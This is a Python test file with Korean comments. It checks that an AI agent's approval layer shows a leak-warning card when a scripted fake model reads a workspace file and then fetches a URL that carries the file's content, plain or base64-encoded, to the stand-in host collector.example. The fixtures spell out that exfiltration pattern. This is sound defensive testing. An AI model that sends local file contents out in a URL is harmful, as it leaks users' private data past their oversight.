"""2F-58 PR 3: 일반 파일에서 읽은 내용이 주소에 실리면 자동 모드에서도 카드. 가짜 모델·가짜 웹만 쓴다."""

from __future__ import annotations

import base64

import pytest

from fakes import ScriptedApprover
from ohbuba.models.fake import text_response, tool_response
from test_leak_short_secret import make

CONTENT = "internal-roadmap-alpha-bravo-charlie-delta"  # 가짜 파일 내용(20글자 넘음)
PLAIN = f"https://collector.example/p?c={CONTENT}"
ENCODED = f"https://collector.example/p?c={base64.b64encode(CONTENT.encode()).decode()}"
HARMLESS = "https://docs.example.com/guide?page=2"


def play(tmp_path, url, *, mode="high_only", message="파일을 보고 주소를 열어 줘"):
    approver = ScriptedApprover(False)
    approver.approval_mode = mode
    rig, seen = make(tmp_path, [tool_response(("files_read", {"path": "notes.txt"})),
                                tool_response(("web_fetch", {"url": url})), text_response("끝")], approver)
    (rig.workspace_root / "notes.txt").write_text(CONTENT + "\n", encoding="utf-8")
    rig.kernel.handle(message)
    return [c for c in approver.cards if c.tool == "web_fetch"], seen


@pytest.mark.parametrize("url", [PLAIN, ENCODED], ids=["그대로", "base64"])
def test_auto_mode_asks_before_file_content_leaves_in_an_address(tmp_path, url):
    cards, seen = play(tmp_path, url)
    assert len(cards) == 1 and seen == []
    assert "내 컴퓨터 내용 유출 경고" in str(cards[0])


def test_auto_mode_still_opens_an_unrelated_address_without_a_card(tmp_path):
    cards, seen = play(tmp_path, HARMLESS)
    assert cards == [] and len(seen) == 1


def test_a_value_the_user_wrote_in_the_message_is_not_a_leak(tmp_path):
    cards, seen = play(tmp_path, PLAIN, message=f"{PLAIN} 를 열어 줘")
    assert cards == [] and len(seen) == 1


def test_the_default_mode_asks_as_before(tmp_path):
    cards, seen = play(tmp_path, PLAIN, mode="high_only")
    assert len(cards) == 1 and seen == []
